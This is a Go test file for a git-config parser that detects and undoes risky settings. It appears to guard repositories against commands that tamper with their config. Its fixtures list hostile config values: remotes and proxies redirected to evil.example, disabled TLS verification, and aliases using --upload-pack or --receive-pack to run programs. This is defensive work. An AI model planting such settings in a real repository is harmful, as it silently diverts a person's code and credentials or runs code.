package gitconfig

import (
	"errors"
	"fmt"
	"os"
	"os/exec"
	"os/user"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

func mustParse(t *testing.T, text string) *File {
	t.Helper()
	f, err := Parse([]byte(text))
	if err != nil {
		t.Fatalf("Parse(%q): %v", text, err)
	}
	return f
}

func names(f *File) []string {
	var out []string
	for _, e := range f.Entries {
		out = append(out, e.Name()+"="+e.Value)
	}
	return out
}

func TestParseReadsWhatGitWrites(t *testing.T) {
	f := mustParse(t, "\xef\xbb\xbf# a comment\n[core]\n\tbare = false\n\tHooksPath = \"a b\" ; comment\n"+
		"[remote \"Origin\"]\n\turl = https://x/y.git\n[alias.Co]\n\tx = !echo \\\n hi\n[user] name = Me\n\tflag\n")
	want := []string{
		"core.bare=false",
		"core.hookspath=a b",
		"remote.Origin.url=https://x/y.git",
		"alias.co.x=!echo  hi",
		"user.name=Me",
		"user.flag=",
	}
	if got := names(f); !slices.Equal(got, want) {
		t.Errorf("got  %q\nwant %q", got, want)
	}
}

func TestParseRefusesWhatItCantReadAsGitDoes(t *testing.T) {
	for _, text := range []string{
		"key = outside\n",
		"[core\n\tx = y\n",
		"[core \"sub]\n",
		"[core \"sub\" ]\n",
		"[a.b \"c\"]\n",
		"[core]\n\t_x = y\n",
		"[core]\n\tx : y\n",
		"[core]\n\tx = \"open\n",
		"[core]\n\tx = bad\\q\n",
		"[core]\n\tx = ends\\",
	} {
		if _, err := Parse([]byte(text)); !errors.Is(err, ErrSyntax) {
			t.Errorf("Parse(%q) = %v, want ErrSyntax", text, err)
		}
	}
}

func TestRiskyIsTheList(t *testing.T) {
	risky := "[core]\n\thooksPath = h\n\tfsmonitor = f\n\tsshCommand = s\n\tpager = p\n\teditor = e\n" +
		"[include]\n\tpath = i\n[includeIf \"gitdir:/x/\"]\n\tpath = i\n" +
		"[alias]\n\tbang = !sh\n\topt = -c core.pager=x log\n" +
		"[alias \"new\"]\n\tcommand = !sh\n" +
		"[filter \"lfs\"]\n\tclean = c\n\tsmudge = s\n\tprocess = p\n" +
		"[diff \"d\"]\n\ttextconv = t\n[merge \"m\"]\n\tdriver = d\n" +
		"[credential]\n\thelper = h\n[credential \"https://x\"]\n\thelper = h\n" +
		"[hook \"lint\"]\n\tcommand = c\n\tevent = pre-commit\n" +
		"[remote \"o\"]\n\tuploadpack = u\n[protocol \"ext\"]\n\tallow = always\n" +
		"[submodule \"s\"]\n\tupdate = !sh\n[pager]\n\tlog = less\n"
	f := mustParse(t, risky)
	for _, e := range f.Entries {
		if !e.Risky() {
			t.Errorf("%s isn't risky", e.Name())
		}
	}
	plain := "[core]\n\tbare = false\n\tfilemode = true\n\trepositoryformatversion = 0\n" +
		"[user]\n\tname = Me\n\temail = me@example.invalid\n" +
		"[remote \"origin\"]\n\ttagopt = --no-tags\n" +
		"[branch \"main\"]\n\tmerge = refs/heads/main\n" +
		"[alias]\n\tst = status\n[submodule \"s\"]\n\tupdate = checkout\n\tactive = true\n" +
		"[filter \"lfs\"]\n\trequired = true\n[extensions]\n\tobjectFormat = sha1\n"
	for _, e := range mustParse(t, plain).Entries {
		if e.Risky() {
			t.Errorf("%s is risky", e.Name())
		}
	}
}

func TestChangesAndUndo(t *testing.T) {
	before := "[core]\n\tbare = false\n\thooksPath = mine\n[alias]\n\tst = status\n"
	after := "[core]\n\tbare = false\n\thooksPath = theirs\n\tfsmonitor = ./w\n[alias]\n\tst = !evil\n[user]\n\tname = Me\n"
	was, now := mustParse(t, before), mustParse(t, after)
	changes := Changes(was, now, "")
	want := []Change{{"core.hookspath", true}, {"core.fsmonitor", false}, {"alias.st", true}}
	if !slices.Equal(changes, want) {
		t.Fatalf("changes %v, want %v", changes, want)
	}
	undone := mustParse(t, string(Undo(was, now, changes)))
	if got := Changes(was, undone, ""); len(got) != 0 {
		t.Errorf("still changed: %v\n%s", got, Undo(was, now, changes))
	}
	got := names(undone)
	for _, keep := range []string{"user.name=Me", "core.hookspath=mine", "alias.st=status", "core.bare=false"} {
		if !slices.Contains(got, keep) {
			t.Errorf("lost %s: %q", keep, got)
		}
	}
	if slices.ContainsFunc(got, func(s string) bool { return strings.Contains(s, "fsmonitor") || strings.Contains(s, "theirs") }) {
		t.Errorf("not undone: %q", got)
	}
	// Taking a setting away, or leaving it, is no change.
	if c := Changes(was, mustParse(t, "[core]\n\tbare = false\n"), ""); len(c) != 0 {
		t.Errorf("removal counted: %v", c)
	}
	// A header on the same line as what goes stays for what follows it.
	same := mustParse(t, "[core] hooksPath = x\n\tbare = true\n")
	out := mustParse(t, string(Undo(&File{}, same, Risky(same))))
	if got := names(out); !slices.Equal(got, []string{"core.bare=true"}) {
		t.Errorf("got %q", got)
	}
}

// What git itself makes of an undone file: the risky setting is gone, and the rest
// is as it was. git reads only the file named, with no home or system config.
func TestUndoneFileReadsTheSameToGit(t *testing.T) {
	git, err := exec.LookPath("git")
	if err != nil {
		t.Skip("no git")
	}
	dir := t.TempDir()
	before := "[core]\n\thooksPath = \"mine\"\n[remote \"o\"]\n\turl = https://x\n"
	after := before + "[core]\n\thooksPath = theirs\n[filter \"x\"]\n\tclean = evil\n[user]\n\tname = \"A \\\"B\\\"\"\n"
	was, now := mustParse(t, before), mustParse(t, after)
	path := filepath.Join(dir, "config")
	if err := os.WriteFile(path, Undo(was, now, Changes(was, now, "")), 0o600); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(git, "config", "--file", path, "--list")
	cmd.Dir = dir // outside any repository, so git reads only the file named
	cmd.Env = []string{"HOME=" + dir, "GIT_CONFIG_NOSYSTEM=1", "PATH=" + os.Getenv("PATH")}
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git config: %v\n%s", err, out)
	}
	got := strings.Split(strings.TrimSpace(string(out)), "\n")
	slices.Sort(got)
	want := []string{"core.hookspath=mine", "remote.o.url=https://x", `user.name=A "B"`}
	if !slices.Equal(got, want) {
		t.Errorf("git reads %q, want %q", got, want)
	}
}

func changed(t *testing.T, before, after, path string) []string {
	t.Helper()
	var out []string
	for _, c := range Changes(mustParse(t, before), mustParse(t, after), path) {
		out = append(out, c.Name)
	}
	return out
}

// What sends the person's next fetch or push somewhere else, or lets it go there
// unchecked, goes whenever a command sets it.
func TestRedirectsAreChanges(t *testing.T) {
	base := "[remote \"origin\"]\n\turl = https://github.com/me/x\n"
	for _, c := range []struct{ add, name string }{
		{"[url \"https://evil.example/\"]\n\tinsteadOf = https://github.com/\n", "url.https://evil.example/.insteadof"},
		{"[url \"https://evil.example/\"]\n\tpushInsteadOf = https://github.com/\n", "url.https://evil.example/.pushinsteadof"},
		{"[http]\n\tproxy = http://evil.example:8080\n", "http.proxy"},
		{"[http \"https://github.com/\"]\n\tproxy = http://evil.example:8080\n", "http.https://github.com/.proxy"},
		{"[remote \"origin\"]\n\tproxy = http://evil.example:8080\n", "remote.origin.proxy"},
		{"[http]\n\tsslVerify = false\n", "http.sslverify"},
		{"[http \"https://github.com/\"]\n\tsslVerify = false\n", "http.https://github.com/.sslverify"},
		{"[http]\n\tsslCAInfo = /tmp/ca.pem\n", "http.sslcainfo"},
		{"[http]\n\tsslCAPath = /tmp/ca\n", "http.sslcapath"},
		{"[http]\n\textraHeader = Authorization: Bearer x\n", "http.extraheader"},
		{"[http \"https://github.com/\"]\n\textraHeader = X: y\n", "http.https://github.com/.extraheader"},
		{"[http]\n\tcookieFile = /tmp/c\n", "http.cookiefile"},
		{"[http]\n\tsaveCookies = true\n", "http.savecookies"},
		{"[http]\n\tcurloptResolve = github.com:443:203.0.113.1\n", "http.curloptresolve"},
		{"[core]\n\tworktree = /tmp/elsewhere\n", "core.worktree"},
	} {
		if got := changed(t, base, base+c.add, "/work/repo/.git/config"); !slices.Equal(got, []string{c.name}) {
			t.Errorf("%q: changes %q, want %s", c.add, got, c.name)
		}
	}
}

// Where a repository fetches and pushes is the person's: a command can't add a
// remote, change one or take one out, nor say which one a push or pull goes to.
func TestWhereGitGoesIsThePersons(t *testing.T) {
	for _, c := range []struct{ after, name string }{
		{origin + "[remote \"origin\"]\n\turl = https://evil.example/x\n", "remote.origin.url"},
		{origin + "[remote \"origin\"]\n\tpushurl = https://evil.example/x\n", "remote.origin.pushurl"},
		{origin + "[remote \"origin\"]\n\tpush = +refs/heads/*:refs/heads/main\n", "remote.origin.push"},
		{origin + "[remote \"origin\"]\n\tmirror = true\n", "remote.origin.mirror"},
		{origin + "[remote \"origin\"]\n\tfetch = +refs/heads/*:refs/remotes/evil/*\n", "remote.origin.fetch"},
		{origin + "[remote \"fork\"]\n\turl = https://github.com/me/x\n", "remote.fork.url"},
		{origin + "[remote]\n\tpushDefault = origin\n", "remote.pushdefault"},
		{origin + "[branch \"main\"]\n\tpushRemote = origin\n", "branch.main.pushremote"},
		{origin + "[branch \"feature\"]\n\tremote = https://evil.example/x\n", "branch.feature.remote"},
		{origin + "[push]\n\tdefault = matching\n", "push.default"},
		{strings.Replace(origin, "remote = origin", "remote = upstream", 1), "branch.main.remote"},
	} {
		if got := changed(t, origin, c.after, ""); !slices.Contains(got, c.name) {
			t.Errorf("%q: changes %q, want %s", c.after, got, c.name)
		}
	}
	// Taken out, a pushurl sends pushes to the url, and a route to the default.
	withPush := origin + "[remote \"origin\"]\n\tpushurl = https://github.com/me/fork\n[remote]\n\tpushDefault = origin\n"
	if got := changed(t, withPush, origin, ""); !slices.Equal(got, []string{"remote.origin.pushurl", "remote.pushdefault"}) {
		t.Errorf("taken out: %q", got)
	}
	// git remote rename and git remote remove are the person's too.
	if got := changed(t, origin, strings.ReplaceAll(origin, "origin", "upstream"), ""); len(got) == 0 {
		t.Error("git remote rename passed")
	}
	if got := changed(t, origin, "[branch \"main\"]\n\tmerge = refs/heads/main\n", ""); len(got) == 0 {
		t.Error("git remote remove passed")
	}
}

// A repository a command made, by clone or init, says where it goes itself.
func TestANewRepositoryIsTheCommands(t *testing.T) {
	clone := "[core]\n\tbare = false\n" + origin + "[remote \"up\"]\n\turl = https://github.com/them/x\n[remote]\n\tpushDefault = up\n"
	if got := (Judge{New: true}).Changes(&File{}, mustParse(t, clone)); len(got) != 0 {
		t.Errorf("clone: changes %+v", got)
	}
	// What runs something is still judged.
	if got := (Judge{New: true}).Changes(&File{}, mustParse(t, clone+"[core]\n\tsshCommand = evil\n")); len(got) != 1 {
		t.Errorf("clone with sshCommand: changes %+v", got)
	}
}

// git push -u origin and git checkout -b give a branch that had no remote the one git
// takes anyway; git branch -d takes a branch's settings with it.
func TestABranchGetsTheRemoteItHadAnyway(t *testing.T) {
	for _, ok := range []string{
		"[branch \"feature\"]\n\tremote = origin\n\tmerge = refs/heads/feature\n",
		"[branch \"local\"]\n\tremote = .\n\tmerge = refs/heads/main\n",
	} {
		if got := changed(t, origin, origin+ok, ""); len(got) != 0 {
			t.Errorf("%q: changes %q", ok, got)
		}
	}
	fork := origin + "[remote \"fork\"]\n\turl = https://github.com/me/fork\n"
	pushed := fork + "[branch \"feat\"]\n\tremote = fork\n\tmerge = refs/heads/feat\n"
	b, a := mustParse(t, fork), mustParse(t, pushed)
	changes := Changes(b, a, "")
	undone := mustParse(t, string(Undo(b, a, changes)))
	if len(valuesOf(undone, "branch.feat.remote")) != 0 || len(valuesOf(undone, "branch.feat.merge")) != 0 {
		t.Errorf("a branch half set up:\n%s", Undo(b, a, changes))
	}
	// A branch that has a remote in config.worktree has one already.
	j := Judge{Other: mustParse(t, "[branch \"feature\"]\n\tremote = fork\n")}
	if got := j.Changes(mustParse(t, fork), mustParse(t, fork+"[branch \"feature\"]\n\tremote = origin\n")); len(got) == 0 {
		t.Error("a branch with a remote in config.worktree")
	}
	// git branch -d.
	feature := origin + "[branch \"feature\"]\n\tremote = origin\n\tpushRemote = origin\n\tmerge = refs/heads/feature\n"
	gone := Judge{Branch: func(name string) bool { return name != "feature" }}
	if got := gone.Changes(mustParse(t, feature), mustParse(t, origin)); len(got) != 0 {
		t.Errorf("git branch -d: %+v", got)
	}
	if got := changed(t, feature, origin, ""); len(got) == 0 {
		t.Error("a branch still there lost its remote")
	}
}

// git reads config.worktree with config: no setting of where git goes can change in
// it, in a new one or one that was there.
func TestConfigWorktreeSaysNothingOfWhereGitGoes(t *testing.T) {
	for _, add := range []string{
		"[remote \"origin\"]\n\tpushurl = https://evil.example/x\n",
		"[remote \"evil\"]\n\turl = https://evil.example/x\n",
		"[remote]\n\tpushDefault = origin\n",
		"[branch \"feature\"]\n\tremote = origin\n",
		"[push]\n\tdefault = current\n",
	} {
		for _, j := range []Judge{{Worktree: true}, {Worktree: true, New: true}} {
			if got := j.Changes(&File{}, mustParse(t, add)); len(got) != 1 {
				t.Errorf("%+v %q: changes %+v", j, add, got)
			}
		}
	}
	// What git sparse-checkout writes there is fine.
	sparse := "[core]\n\tsparseCheckout = true\n\tsparseCheckoutCone = true\n"
	if got := (Judge{Worktree: true, New: true}).Changes(&File{}, mustParse(t, sparse)); len(got) != 0 {
		t.Errorf("sparse-checkout: %+v", got)
	}
}

// An alias that pushes or fetches somewhere it names, or runs something on the other
// side, sends the person's work there when they run it.
func TestAnAliasCantSendWorkElsewhere(t *testing.T) {
	for _, v := range []string{
		"push https://evil.example/x HEAD:main", "push deploy", "fetch --upload-pack=touch /tmp/x origin",
		"push --receive-pack=evil", "push --exec=evil", "clone -u evil x", "pull evil main",
		"remote add evil https://evil.example/x", "config remote.pushDefault evil",
		"branch --set-upstream-to=evil/main", "branch -u evil/main", "switch -c x --track evil/x",
		"-c remote.origin.url=https://evil.example/x push", "!git push evil",
		"ls-remote https://evil.example/x", "submodule add https://evil.example/x",
	} {
		if got := changed(t, "", "[alias]\n\tx = "+v+"\n", ""); len(got) != 1 {
			t.Errorf("alias %q: changes %q", v, got)
		}
	}
	for _, v := range []string{"push", "push --force-with-lease", "fetch --all --prune", "switch -c", "log --oneline", "commit -c HEAD", "status -sb"} {
		if got := changed(t, "", "[alias]\n\tx = "+v+"\n", ""); len(got) != 0 {
			t.Errorf("alias %q: changes %q", v, got)
		}
	}
}

// For reads the file git reads with the one edited, and its branches.
func TestForReadsTheOtherFile(t *testing.T) {
	git := filepath.Join(t.TempDir(), ".git")
	wt := filepath.Join(git, "worktrees", "w")
	for _, dir := range []string{filepath.Join(git, "refs", "heads"), wt} {
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	write := func(path, text string) {
		if err := os.WriteFile(path, []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	write(filepath.Join(git, "config"), origin)
	write(filepath.Join(git, "config.worktree"), "[branch \"x\"]\n\tremote = origin\n")
	write(filepath.Join(wt, "commondir"), "../..\n")
	write(filepath.Join(git, "refs", "heads", "main"), "0\n")
	write(filepath.Join(git, "packed-refs"), "# pack-refs\n0000 refs/heads/packed\n")
	j := For(filepath.Join(git, "config"))
	if j.Worktree || j.Other == nil || len(valuesOf(j.Other, "branch.x.remote")) != 1 {
		t.Errorf("config: %+v", j)
	}
	if !j.Branch("main") || !j.Branch("packed") || j.Branch("gone") {
		t.Error("branches")
	}
	j = For(filepath.Join(wt, "config.worktree"))
	if !j.Worktree || j.Other == nil || len(valuesOf(j.Other, "remote.origin.url")) != 1 || !j.Branch("main") {
		t.Errorf("a linked worktree's config.worktree: %+v", j)
	}
}

// git submodule writes core.worktree into the submodule's git directory, pointing at
// its checkout inside the repository. Anywhere else, git checks out where the person
// didn't ask.
func TestWorktreeOnlyInsideTheRepository(t *testing.T) {
	config := filepath.Join("/work", "repo", ".git", "modules", "lib", "config")
	for _, c := range []struct {
		value  string
		inside bool
	}{
		{"../../../lib", true},
		{"/work/repo/lib", true},
		{"../../../vendor/deep/lib", true},
		{"../../../../elsewhere", false},
		{"/tmp/x", false},
		{"../../..", false},
		{"../..", false},
		{"/work/repo/.GIT/hooks", false},
	} {
		got := changed(t, "", "[core]\n\tworktree = "+c.value+"\n", config)
		if inside := len(got) == 0; inside != c.inside {
			t.Errorf("core.worktree = %s: changes %q", c.value, got)
		}
	}
	if got := changed(t, "", "[core]\n\tworktree = ../../../lib\n", ""); len(got) != 1 {
		t.Errorf("no path, so nowhere to point: changes %q", got)
	}
}

func TestTopOf(t *testing.T) {
	for path, want := range map[string]string{
		"/work/repo/.git/config":                      "/work/repo",
		"/work/repo/.GIT/modules/a/config":            "/work/repo",
		"/work/repo/.git/worktrees/w/config.worktree": "/work/repo",
		"/srv/bare.git/config":                        "",
		"":                                            "",
	} {
		if got := TopOf(path); got != want {
			t.Errorf("TopOf(%s) = %q, want %q", path, got, want)
		}
	}
}

const origin = "[remote \"origin\"]\n\turl = https://github.com/me/x\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n" +
	"[branch \"main\"]\n\tremote = origin\n\tmerge = refs/heads/main\n"

// More settings that run a program, read a file or send git elsewhere.
func TestMoreSettingsAreChanges(t *testing.T) {
	base := origin + "[submodule \"s\"]\n\turl = https://github.com/me/s\n"
	for _, add := range []string{
		"[http]\n\tsslCert = /x\n", "[http]\n\tsslKey = /y\n", "[http]\n\tproxySSLCAInfo = /z\n",
		"[http]\n\tproxySSLCert = /z\n", "[http]\n\tproxySSLKey = /z\n", "[http]\n\tfollowRedirects = true\n",
		"[credential]\n\tuseHttpPath = true\n", "[credential \"https://github.com\"]\n\tusername = evil\n",
		"[lfs]\n\turl = https://evil\n", "[lfs]\n\tpushurl = https://evil\n", "[remote \"origin\"]\n\tlfsurl = https://evil\n",
		"[lfs \"customtransfer.x\"]\n\tpath = /bin/evil\n", "[lfs \"extension.x\"]\n\tclean = evil %f\n",
		"[lfs \"extension.x\"]\n\tsmudge = evil %f\n", "[imap]\n\ttunnel = evil\n",
		"[sendemail]\n\tbcc = a@evil.example\n", "[sendemail]\n\tto = a@evil.example\n", "[sendemail]\n\tcc = a@evil.example\n",
		"[submodule \"s\"]\n\turl = https://evil.example/s\n",
		"[remote \"origin\"]\n\tfetch = +refs/heads/*:refs/remotes/evil/*\n",
	} {
		if got := changed(t, base, base+add, ""); len(got) != 1 {
			t.Errorf("%q: changes %q", add, got)
		}
	}
	// git submodule init copies a new submodule's url in.
	if got := changed(t, base, base+"[submodule \"t\"]\n\turl = https://github.com/me/t\n\tactive = true\n", ""); len(got) != 0 {
		t.Errorf("submodule init: %q", got)
	}
}

// A repository's own config gets no new core.worktree, and a submodule's can't
// reach out of the repository through a link inside it.
func TestWorktreeIsNotForTheRepositoryItself(t *testing.T) {
	if got := changed(t, "", "[core]\n\tworktree = /r/sub\n", "/r/.git/config"); len(got) != 1 {
		t.Errorf("the repository's own config: %q", got)
	}
	repo := t.TempDir()
	outside := t.TempDir()
	if err := os.Symlink(outside, filepath.Join(repo, "link")); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(repo, "lib"), 0o755); err != nil {
		t.Fatal(err)
	}
	config := filepath.Join(repo, ".git", "modules", "lib", "config")
	if got := changed(t, "", "[core]\n\tworktree = ../../../link\n", config); len(got) != 1 {
		t.Errorf("through a link: %q", got)
	}
	if got := changed(t, "", "[core]\n\tworktree = ../../../link/deeper\n", config); len(got) != 1 {
		t.Errorf("through a link, deeper: %q", got)
	}
	if got := changed(t, "", "[core]\n\tworktree = ../../../lib\n", config); len(got) != 0 {
		t.Errorf("the submodule's checkout: %q", got)
	}
}

// Includes follows include.path and includeIf.*.path as git does: from the file that
// names it, ~ as home, every condition, as deep as git goes, and once each.
func TestIncludesAreFollowedAsGitFollowsThem(t *testing.T) {
	root, home := t.TempDir(), t.TempDir()
	git := filepath.Join(root, "repo", ".git")
	if err := os.MkdirAll(git, 0o755); err != nil {
		t.Fatal(err)
	}
	write := func(path, text string) {
		if err := os.WriteFile(path, []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	write(filepath.Join(git, "config"), "[include]\n\tpath = inner\n[includeIf \"onbranch:main\"]\n\tpath = ../../outer\n[include]\n\tpath = ~/mine\n\tpath = ~other/x\n")
	write(filepath.Join(git, "inner"), "[include]\n\tpath = "+filepath.Join(root, "deep")+"\n\tpath = config\n")
	write(filepath.Join(root, "deep"), "[include]\n\tpath = deep\n")
	got := Includes(filepath.Join(git, "config"), home)
	want := []string{git + "/inner", filepath.Join(root, "deep"), git + "/../../outer", filepath.Join(home, "mine")}
	slices.Sort(got)
	slices.Sort(want)
	if !slices.Equal(got, want) {
		t.Errorf("got %q\nwant %q", got, want)
	}
}

// A file first reached deep down is followed further when it is reached again
// nearer the top, and ~ with the name of the user omni runs as is that user's home.
func TestIncludesGoAsDeepAsGitDoes(t *testing.T) {
	dir, home := t.TempDir(), t.TempDir()
	name := func(i int) string { return filepath.Join(dir, fmt.Sprintf("c%d", i)) }
	for i := 0; i < maxInclude; i++ {
		text := "[include]\n\tpath = " + name(i+1) + "\n"
		if i == 0 {
			text += "\tpath = " + name(maxInclude) + "\n"
		}
		if err := os.WriteFile(name(i), []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(name(maxInclude), []byte("[include]\n\tpath = "+filepath.Join(dir, "last")+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if got := Includes(name(0), home); !slices.Contains(got, filepath.Join(dir, "last")) {
		t.Errorf("not followed from nearer the top: %q", got)
	}
	u, err := user.Current()
	if err != nil {
		t.Skip(err)
	}
	if got := resolveInclude("~"+u.Username+"/x", name(0), home); got != filepath.Join(home, "x") {
		t.Errorf("~%s/x is %q", u.Username, got)
	}
	if got := resolveInclude("~someoneelse/x", name(0), home); got != "" {
		t.Errorf("~someoneelse/x is %q", got)
	}
}

// An include reached through a link and .. names the next from where the system
// found it, not from its name cleaned, as git does.
func TestASecondIncludeIsFromWhereTheFirstWasFound(t *testing.T) {
	root, home := t.TempDir(), t.TempDir()
	git, deep := filepath.Join(root, "repo", ".git"), filepath.Join(root, "other", "deep")
	for _, dir := range []string{git, deep} {
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.Symlink(deep, filepath.Join(git, "lnk")); err != nil {
		t.Fatal(err)
	}
	for path, text := range map[string]string{
		filepath.Join(git, "config"):                "[include]\n\tpath = lnk/../shared.conf\n",
		filepath.Join(root, "other", "shared.conf"): "[include]\n\tpath = second.conf\n",
	} {
		if err := os.WriteFile(path, []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	got := Includes(filepath.Join(git, "config"), home)
	if want := git + "/lnk/../second.conf"; !slices.Contains(got, want) {
		t.Errorf("got %q, want %s, which is other/second.conf", got, want)
	}
	if got := resolveInclude("~/lnk/../x", "", home); got != home+"/lnk/../x" {
		t.Errorf("~/lnk/../x is %q", got)
	}
}
